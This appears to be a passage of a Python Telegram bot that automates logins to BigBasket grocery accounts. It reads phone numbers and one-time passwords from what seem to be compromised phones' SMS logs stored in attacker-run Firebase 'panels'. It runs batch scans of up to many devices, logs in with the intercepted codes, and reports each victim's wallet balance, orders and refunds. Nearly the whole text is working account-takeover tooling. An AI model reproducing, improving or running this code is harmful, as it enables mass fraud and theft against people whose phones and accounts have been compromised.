            disable_web_page_preview=True,
        )
    except BadRequest as e:
        err = str(e).lower()
        if "custom_emoji" in err or "emoji" in err or "parse" in err:
            log.warning("Custom emoji rejected, falling back to plain emoji: %s", e)
            return await ctx.bot.send_message(
                chat_id=chat_id,
                text=strip_premium_emojis(text),
                parse_mode="HTML",
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        raise


async def safe_edit(msg, text: str, reply_markup=None):
    try:
        return await msg.edit_text(
            text,
            parse_mode="HTML",
            reply_markup=reply_markup,
            disable_web_page_preview=True,
        )
    except BadRequest as e:
        err = str(e).lower()
        if "message is not modified" in err:
            return msg
        if "custom_emoji" in err or "emoji" in err or "parse" in err:
            log.warning("Custom emoji rejected on edit, falling back: %s", e)
            return await msg.edit_text(
                strip_premium_emojis(text),
                parse_mode="HTML",
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        raise


def _append_wallet_and_orders(
    lines: list[str],
    wallet: Optional[dict],
    wallet_err: Optional[str],
    orders: Optional[list[dict]],
    orders_err: Optional[str],
) -> None:
    lines.append(f"{pe('wallet', '💰')} <b>Wallet</b>")
    if wallet is not None:
        total = fmt_rupee(wallet.get("total_balance", 0))
        curr = fmt_rupee(wallet.get("current_wallet_balance", 0))
        lines.append(f"• Balance: <b>{esc(total)}</b> (Current: {esc(curr)})")
        if wallet.get("negative_balance"):
            lines.append(f"• Negative: <b>{esc(fmt_rupee(wallet.get('negative_balance')))}</b>")
    else:
        lines.append(f"• {pe('warn', '⚠️')} {esc(wallet_err or 'Unable to fetch wallet')}")

    lines.append("")
    lines.append(f"{pe('orders', '📦')} <b>Delivered Orders (Latest {MAX_RECENT_ORDERS})</b>")

    if orders is not None:
        recent = orders[:MAX_RECENT_ORDERS]
        if not recent:
            lines.append("• No delivered orders found.")
        else:
            for o in recent:
                amt = fmt_rupee(
                    o.get("final_total") or o.get("sub_total") or o.get("food_total") or 0
                )
                date_str = format_order_date(o)
                lines.append(f"• <b>{esc(amt)}</b>  {esc(date_str)}")
                refund = extract_refund_summary(o)
                if refund:
                    lines.append(f"   {pe('refund', '↩️')} refund - <b>{esc(refund)}</b>")
    else:
        lines.append(f"• {pe('warn', '⚠️')} {esc(orders_err or 'Unable to fetch orders')}")


def format_result_message(
    mobile: str,
    wallet: Optional[dict],
    wallet_err: Optional[str],
    orders: Optional[list[dict]],
    orders_err: Optional[str],
) -> str:
    lines = [
        f"{pe('check', '✅')} <b>Account:</b> <code>{esc(mobile)}</code>",
        "",
    ]
    _append_wallet_and_orders(lines, wallet, wallet_err, orders, orders_err)
    return "\n".join(lines)


def multi_device_success_card(
    idx: int,
    total_count: int,
    url: str,
    dev_id: str,
    phone: str,
    otp: str,
    wallet: Optional[dict],
    wallet_err: Optional[str],
    orders: Optional[list[dict]],
    orders_err: Optional[str],
) -> str:
    lines = [
        f"{pe('check', '✅')} <b>[{idx}/{total_count}] Device Complete</b>",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Panel: <code>{esc(url)}</code>",
        f"🏷️ Device: <code>{esc(dev_id)}</code>",
        f"{pe('phone', '📱')} Number: <code>{esc(phone)}</code>",
        f"{pe('otp', '🔑')} OTP: <code>{esc(otp)}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━",
    ]
    _append_wallet_and_orders(lines, wallet, wallet_err, orders, orders_err)
    return "\n".join(lines)


def multi_device_fail_card(
    idx: int,
    total_count: int,
    url: str,
    dev_id: str,
    reason: str,
    phone: Optional[str] = None,
    otp: Optional[str] = None,
) -> str:
    lines = [
        f"{pe('warn', '❌')} <b>[{idx}/{total_count}] Device Failed</b>",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Panel: <code>{esc(url)}</code>",
        f"🏷️ Device: <code>{esc(dev_id)}</code>",
    ]
    if phone:
        lines.append(f"{pe('phone', '📱')} Number: <code>{esc(phone)}</code>")
    if otp:
        lines.append(f"{pe('otp', '🔑')} OTP: <code>{esc(otp)}</code>")
    lines.extend([
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🛑 Reason: <i>{esc(reason)}</i>",
    ])
    return "\n".join(lines)


def _render_dashboard(
    pairs: list[tuple[str, str]],
    stages: list[str],
    total_count: int,
    finished: bool = False,
    aborted: bool = False,
) -> str:
    if aborted:
        title = "🛑 <b>Batch Scan Aborted</b>"
    elif finished:
        title = "🏁 <b>Batch Scan Finished</b> ✅"
    else:
        title = f"{pe('search', '🚀')} <b>Scanning {total_count} Device(s)…</b>"

    lines = [title, "━━━━━━━━━━━━━━━━━━━━━━"]
    show_limit = 15
    for idx, ((_, dev_id), stage) in enumerate(zip(pairs[:show_limit], stages[:show_limit]), 1):
        lines.append(f"<b>{idx}.</b> <code>{esc(dev_id)}</code> — {esc(stage)}")

    if total_count > show_limit:
        done_rest = sum(1 for s in stages[show_limit:] if s.startswith(("✅", "❌", "🛑", "⏰")))
        lines.append(f"<i>…and {total_count - show_limit} more ({done_rest} finished)</i>")

    return "\n".join(lines)


def clear_flow(ctx: ContextTypes.DEFAULT_TYPE):
    for key in ("state", "mobile", "bb_client"):
        ctx.user_data.pop(key, None)


def trigger_abort(ctx: ContextTypes.DEFAULT_TYPE) -> bool:
    ev: Optional[asyncio.Event] = ctx.user_data.get("abort_event")
    if ev and not ev.is_set():
        ev.set()
        return True
    return False


async def prompt_main_menu(target, ctx: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    clear_flow(ctx)
    text = (
        f"{pe('wave', '👋')} <b>BigBasket Wallet &amp; Orders Bot</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>Single Check</b>\n"
        f"   ↳ Send a 10-digit number → enter OTP → get wallet &amp; orders.\n\n"
        f"🔥 <b>Multiple Check (Auto-OTP)</b>\n"
        f"   ↳ Paste Firebase URL + Device ID pairs (or upload a <code>.txt</code> file) → auto-extracts number, fetches OTP &amp; logs in.\n\n"
        f"Choose a mode below:"
    )
    if edit:
        await safe_edit(target, text, reply_markup=main_menu_kb())
    else:
        await safe_send(target, text, reply_markup=main_menu_kb())


async def prompt_for_mobile(target, ctx: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    clear_flow(ctx)
    ctx.user_data["state"] = "awaiting_mobile"
    text = (
        f"{pe('wave', '👋')} <b>Single Check — BigBasket</b>\n\n"
        f"{pe('phone', '📱')} Send your <b>10-digit mobile number</b> to get started."
    )
    if edit:
        await safe_edit(target, text, reply_markup=cancel_kb())
    else:
        await safe_send(target, text, reply_markup=cancel_kb())


async def prompt_for_multi(target, ctx: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    clear_flow(ctx)
    ctx.user_data["state"] = "awaiting_multi"
    text = (
        f"🔥 <b>Multiple Check (Firebase Auto-OTP)</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📥 Paste your <b>Firebase URL + Device ID</b> pairs below "
        f"(or upload a <code>.txt</code> file).\n\n"
        f"🎯 <b>Example Format:</b>\n"
        f"<code>https://your-panel-default-rtdb.firebaseio.com</code>\n"
        f"<code>ca67cb81fe3d56a1</code>\n\n"
        f"✨ <i>You can paste 1 or up to {MAX_BATCH_SIZE} pairs at once!</i>"
    )
    if edit:
        await safe_edit(target, text, reply_markup=cancel_kb())
    else:
        await safe_send(target, text, reply_markup=cancel_kb())


async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user or not is_authorized(user.id):
        await safe_send(update.message, f"{pe('warn', '⛔')} You are not authorized to use this bot.")
        return
    if ctx.user_data.get("state") == "multi_running":
        await safe_send(
            update.message,
            f"{pe('warn', '⏳')} A batch scan is currently running. Tap <b>Abort Scan</b> or send /cancel to stop it.",
            reply_markup=running_abort_kb(),
        )
        return
    await prompt_main_menu(update.message, ctx, edit=False)


async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user or not is_authorized(user.id):
        return
    if ctx.user_data.get("state") == "multi_running":
        trigger_abort(ctx)
        await safe_send(
            update.message,
            "🛑 Aborting batch scan… please wait a moment.",
        )
        return
    clear_flow(ctx)
    await safe_send(
        update.message,
        f"{pe('warn', '✖')} Cancelled.",
        reply_markup=another_search_kb(),
    )


async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if not q:
        return
    user = update.effective_user
    if not user or not is_authorized(user.id):
        await q.answer("Unauthorized.", show_alert=True)
        return

    await q.answer()
    data = q.data or ""
    if data == "abort_multi":
        if trigger_abort(ctx):
            await safe_edit(
                q.message,
                "🛑 <b>Aborting batch scan…</b>\n<i>Finishing active requests cleanly.</i>",
                reply_markup=None,
            )
        return

    if ctx.user_data.get("state") == "multi_running":
        await safe_send_chat(
            ctx,
            q.message.chat_id,
            f"{pe('warn', '⏳')} A batch scan is running. Tap <b>Abort Scan</b> or /cancel first.",
            reply_markup=running_abort_kb(),
        )
        return

    if data in ("new_search", "mode_single"):
        await prompt_for_mobile(q.message, ctx, edit=False)
    elif data == "mode_multi":
        await prompt_for_multi(q.message, ctx, edit=False)
    elif data == "main_menu":
        await prompt_main_menu(q.message, ctx, edit=False)
    elif data == "cancel_search":
        clear_flow(ctx)
        await safe_edit(
            q.message,
            f"{pe('warn', '✖')} Search cancelled.",
            reply_markup=another_search_kb(),
        )


async def _start_batch_scan(
    ctx: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    pairs: list[tuple[str, str]],
    skipped_lines: list[str],
) -> None:
    clear_flow(ctx)
    ctx.user_data["state"] = "multi_running"
    abort_event = asyncio.Event()
    ctx.user_data["abort_event"] = abort_event

    if skipped_lines:
        preview = "\n".join(f"• <code>{esc(x[:60])}</code>" for x in skipped_lines[:5])
        extra = f"\n<i>…and {len(skipped_lines) - 5} more</i>" if len(skipped_lines) > 5 else ""
        await safe_send_chat(
            ctx,
            chat_id,
            f"{pe('warn', '⚠️')} <b>Skipped {len(skipped_lines)} unrecognized line(s):</b>\n{preview}{extra}",
        )

    ctx.user_data["batch_task"] = asyncio.create_task(
        _run_batch(ctx, chat_id, pairs, abort_event)
    )


async def _run_batch(
    ctx: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    pairs: list[tuple[str, str]],
    abort_event: asyncio.Event,
) -> None:
    t0 = time.monotonic()
    total_count = len(pairs)
    stages: list[str] = ["🕒 Queued"] * total_count
    results: list[dict] = []
    results_lock = asyncio.Lock()

    dash_msg = await safe_send_chat(
        ctx,
        chat_id,
        _render_dashboard(pairs, stages, total_count),
        reply_markup=running_abort_kb(),
    )

    last_dash_update = 0.0
    dash_lock = asyncio.Lock()

    async def update_dash(force: bool = False) -> None:
        nonlocal last_dash_update
        now = time.monotonic()
        if not force and (now - last_dash_update) < 1.2:
            return
        async with dash_lock:
            now = time.monotonic()
            if not force and (now - last_dash_update) < 1.2:
                return
            last_dash_update = now
            await safe_edit(
                dash_msg,
                _render_dashboard(pairs, stages, total_count),
                reply_markup=None if abort_event.is_set() else running_abort_kb(),
            )

    sem = asyncio.Semaphore(BATCH_CONCURRENCY)

    async def process_one(idx: int, url: str, dev_id: str) -> None:
        pos = idx - 1
        async with sem:
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return

            stages[pos] = "🔍 Locating device…"
            await update_dash()
            located = await locate_device(url, dev_id, abort_event=abort_event)
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return

            meta = located["meta"]
            msg_path = located["msg_path"]
            if meta is None:
                stages[pos] = "❌ Not found"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "Device ID not found in any known panel root.",
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            stages[pos] = "📱 Extracting phone…"
            await update_dash()
            phone = await find_phone(url, dev_id, meta)
            if not phone:
                stages[pos] = "❌ No phone"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "No mobile number found in metadata or SMS logs.",
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            msg_path, before_keys = await snapshot_msg_keys(url, dev_id, msg_path)

            stages[pos] = f"⬆️ Sending OTP ({phone})…"
            await update_dash()
            client = BBClient()
            try:
                await asyncio.to_thread(client.send_otp, phone)
            except BBError as e:
                stages[pos] = "❌ OTP send failed"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(idx, total_count, url, dev_id, str(e), phone=phone),
                )
                async with results_lock:
                    results.append({"ok": False})
                return
            except Exception as e:
                log.exception("Unexpected error in batch send_otp")
                stages[pos] = "❌ OTP send error"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(idx, total_count, url, dev_id, str(e), phone=phone),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            if not msg_path:
                stages[pos] = "❌ No SMS node"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "Device has no SMS node (not a panel device or offline).",
                        phone=phone,
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            stages[pos] = f"🕒 Waiting OTP ({OTP_WAIT_SECS}s)…"
            await update_dash()
            otp = await wait_for_otp(url, msg_path, before_keys, abort_event=abort_event)
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return
            if not otp:
                stages[pos] = "⏰ OTP timeout"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        f"No new BigBasket OTP SMS arrived within {OTP_WAIT_SECS}s ({msg_path}).",
                        phone=phone,
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            stages[pos] = f"🔑 Verifying {otp}…"
            await update_dash()
            try:
                await asyncio.to_thread(client.verify_otp, otp)
            except BBError as e:
                stages[pos] = "❌ Verify failed"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id, str(e), phone=phone, otp=otp
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return
            except Exception as e:
                log.exception("Unexpected error in batch verify_otp")
                stages[pos] = "❌ Verify error"
                await update_dash()
                await safe_send_chat(
                    ctx,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id, str(e), phone=phone, otp=otp
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            stages[pos] = "💰 Fetching wallet & orders…"
            await update_dash()

            wallet_data = None
            wallet_err = None
            try:
                wallet_data = await asyncio.to_thread(client.wallet)
            except BBError as e:
                wallet_err = str(e)
            except Exception as e:
                log.exception("Unexpected error in batch wallet")
                wallet_err = str(e)

            orders_data = None
            orders_err = None
            try:
                orders_data = await asyncio.to_thread(client.fetch_orders, 1)
            except BBError as e:
                orders_err = str(e)
            except Exception as e:
                log.exception("Unexpected error in batch fetch_orders")
                orders_err = str(e)

            bal_lbl = (
                fmt_rupee(wallet_data.get("total_balance", 0))
                if wallet_data is not None
                else "Done"
            )
            stages[pos] = f"✅ {bal_lbl}"
            await update_dash()

            await safe_send_chat(
                ctx,
                chat_id,
                multi_device_success_card(
                    idx, total_count, url, dev_id, phone, otp,
                    wallet_data, wallet_err, orders_data, orders_err,
                ),
            )
            async with results_lock:
                results.append({"ok": True})

    try:
        tasks = [
            asyncio.create_task(process_one(idx, url, dev_id))
            for idx, (url, dev_id) in enumerate(pairs, 1)
        ]
        await asyncio.gather(*tasks, return_exceptions=True)
    except Exception as exc:
        log.exception("Batch scan unexpected error: %s", exc)
    finally:
        aborted = abort_event.is_set()
        elapsed = time.monotonic() - t0
        ok_cnt = sum(1 for r in results if r.get("ok"))
        fail_cnt = len(results) - ok_cnt

        await safe_edit(
            dash_msg,
            _render_dashboard(pairs, stages, total_count, finished=True, aborted=aborted),
            reply_markup=None,
        )

        header = "🛑 <b>Batch Scan Aborted</b>" if aborted else "🏁 <b>Batch Scan Complete</b>"
        summary = (
            f"{header}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 Scanned: <code>{total_count}</code> | "
            f"✅ Success: <code>{ok_cnt}</code> | "
            f"❌ Failed: <code>{fail_cnt}</code>\n"
            f"⏰ Time: <code>{elapsed:.1f}s</code>"
        )
        await safe_send_chat(ctx, chat_id, summary, reply_markup=post_multi_kb())

        ctx.user_data["state"] = None
        ctx.user_data.pop("abort_event", None)
        ctx.user_data.pop("batch_task", None)


async def _handle_multi_raw_input(msg, ctx: ContextTypes.DEFAULT_TYPE, raw: str) -> None:
    parsed = parse_firebase_pairs(raw)
    if not parsed.pairs:
        await safe_send(
            msg,
            f"{pe('warn', '⚠️')} No valid <b>Firebase URL + Device ID</b> pairs found.\n\n"
            f"Example:\n<code>https://your-panel-default-rtdb.firebaseio.com</code>\n"
            f"<code>ca67cb81fe3d56a1</code>",
            reply_markup=cancel_kb(),
        )
        return
    if len(parsed.pairs) > MAX_BATCH_SIZE:
        await safe_send(
            msg,
            f"{pe('warn', '⚠️')} Too many pairs ({len(parsed.pairs)}). Maximum per batch is <b>{MAX_BATCH_SIZE}</b>.",
            reply_markup=cancel_kb(),
        )
        return
    await _start_batch_scan(ctx, msg.chat_id, parsed.pairs, parsed.skipped_lines)


async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    user = update.effective_user
    if not msg or not msg.document or not user or not is_authorized(user.id):
        return

    if ctx.user_data.get("state") == "multi_running":
        await safe_send(
            msg,
            f"{pe('warn', '⏳')} A batch scan is currently running. Tap <b>Abort Scan</b> or /cancel first.",
            reply_markup=running_abort_kb(),
        )
        return

    doc = msg.document
    if doc.file_size and doc.file_size > 512 * 1024:
        await safe_send(
            msg,
            f"{pe('warn', '⚠️')} File too large (max 512 KB).",
            reply_markup=cancel_kb(),
        )
        return

    try:
        tg_file = await doc.get_file()
        raw_bytes = await tg_file.download_as_bytearray()
        text = raw_bytes.decode("utf-8", errors="ignore")
    except Exception as e:
        await safe_send(msg, f"{pe('warn', '❌')} Could not read file: {esc(str(e))}")
        return

    await _handle_multi_raw_input(msg, ctx, text)


async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    user = update.effective_user
    if not msg or not user or not is_authorized(user.id):
        return

    state = ctx.user_data.get("state")
    raw = (msg.text or "").strip()

    if state == "multi_running":
        await safe_send(
            msg,
            f"{pe('warn', '⏳')} A batch scan is currently running. Tap <b>Abort Scan</b> or /cancel first.",
            reply_markup=running_abort_kb(),
        )
        return

    if state == "awaiting_multi":
        await _handle_multi_raw_input(msg, ctx, raw)
        return

    if state == "awaiting_mobile":
        mobile = parse_mobile(raw)
        if not mobile:
            await safe_send(
                msg,
                f"{pe('warn', '⚠️')} Please send a valid <b>10-digit Indian mobile number</b> (starting with 6–9).",
                reply_markup=cancel_kb(),
            )
            return

        status = await safe_send(msg, f"{pe('search', '⏳')} Sending OTP to <code>{esc(mobile)}</code>…")
        client = BBClient()
        try:
            await asyncio.to_thread(client.send_otp, mobile)
        except BBError as e:
            clear_flow(ctx)
            await safe_edit(
                status,
                f"{pe('warn', '❌')} {esc(str(e))}",
                reply_markup=another_search_kb(),
            )
            return
        except Exception as e:
            log.exception("Unexpected error in send_otp")
            clear_flow(ctx)
            await safe_edit(
                status,
                f"{pe('warn', '❌')} Unexpected error sending OTP: {esc(str(e))}",
                reply_markup=another_search_kb(),
            )
            return

        ctx.user_data["bb_client"] = client
        ctx.user_data["mobile"] = mobile
        ctx.user_data["state"] = "awaiting_otp"
        await safe_edit(
            status,
            f"{pe('otp', '📩')} OTP sent to <code>{esc(mobile)}</code>.\n"
            f"Reply with the <b>OTP</b> you received:",
            reply_markup=cancel_kb(),
        )
        return

    if state == "awaiting_otp":
        otp = parse_otp(raw)
        client: Optional[BBClient] = ctx.user_data.get("bb_client")
        mobile = ctx.user_data.get("mobile") or ""
        if not client or not mobile:
            await prompt_for_mobile(msg, ctx, edit=False)
            return
        if not otp:
            await safe_send(
                msg,
                f"{pe('warn', '⚠️')} Please enter the numeric <b>OTP</b> (4–8 digits).",
                reply_markup=cancel_kb(),
            )
            return

        status = await safe_send(msg, f"{pe('search', '⏳')} Verifying OTP and fetching wallet & orders…")
        try:
            await asyncio.to_thread(client.verify_otp, otp)
        except BBError as e:
            await safe_edit(
                status,
                f"{pe('warn', '❌')} {esc(str(e))}\n\nSend the OTP again or tap <b>Another Search</b>.",
                reply_markup=another_search_kb(),
            )
            return
        except Exception as e:
            log.exception("Unexpected error in verify_otp")
            clear_flow(ctx)
            await safe_edit(
                status,
                f"{pe('warn', '❌')} Unexpected login error: {esc(str(e))}",
                reply_markup=another_search_kb(),
            )
            return

        wallet_data = None
        wallet_err = None
        try:
            wallet_data = await asyncio.to_thread(client.wallet)
        except BBError as e:
            wallet_err = str(e)
        except Exception as e:
            log.exception("Unexpected error in wallet")
            wallet_err = str(e)

        orders_data = None
        orders_err = None
        try:
            orders_data = await asyncio.to_thread(client.fetch_orders, 1)
        except BBError as e:
            orders_err = str(e)
        except Exception as e:
            log.exception("Unexpected error in fetch_orders")
            orders_err = str(e)

        clear_flow(ctx)
        result_text = format_result_message(
            mobile, wallet_data, wallet_err, orders_data, orders_err
        )
        await safe_edit(status, result_text, reply_markup=another_search_kb())
        return

    # Idle state — accept a 10-digit mobile number or Firebase URL+device pairs directly
    mobile = parse_mobile(raw)
    if mobile:
        ctx.user_data["state"] = "awaiting_mobile"
        await on_text(update, ctx)
        return

    if _EXTRACT_URL_RE.search(raw):
        parsed = parse_firebase_pairs(raw)
        if parsed.pairs:
            if len(parsed.pairs) > MAX_BATCH_SIZE:
                await safe_send(
                    msg,
                    f"{pe('warn', '⚠️')} Too many pairs ({len(parsed.pairs)}). Maximum per batch is <b>{MAX_BATCH_SIZE}</b>.",
                    reply_markup=cancel_kb(),
                )
                return
            await _start_batch_scan(ctx, msg.chat_id, parsed.pairs, parsed.skipped_lines)
            return

    await prompt_main_menu(msg, ctx, edit=False)


async def on_error(update: object, ctx: ContextTypes.DEFAULT_TYPE):
    err = getattr(ctx, "error", None)
    if isinstance(err, (TimedOut, NetworkError)):
        log.warning("Transient Telegram network error: %s", err)
        return
    if isinstance(err, Forbidden):
        log.warning("Bot blocked by user: %s", err)
        return
    log.error("Unhandled exception on update %s", update, exc_info=err)
    try:
        if isinstance(update, Update) and update.effective_message:
            await safe_send(
                update.effective_message,
                f"{pe('warn', '⚠️')} Something went wrong. Please try again.",
                reply_markup=another_search_kb(),
            )
    except Exception:
        pass


async def _post_shutdown(_application: Application) -> None:
    await fb_close()


def main():
    token = (BOT_TOKEN or "").strip()
    if not token or token == "YOUR_BOT_TOKEN_HERE":
        sys.exit(
            "Set BOT_TOKEN in bot.py or via the BOT_TOKEN environment variable before running."
        )

    app = (
        Application.builder()
        .token(token)
        .connect_timeout(30)
        .read_timeout(30)
        .write_timeout(30)
        .pool_timeout(30)
        .get_updates_connect_timeout(30)
        .get_updates_read_timeout(60)
        .post_shutdown(_post_shutdown)
        .build()
    )
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_error_handler(on_error)

    log.info("bb-tg-bot starting…")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
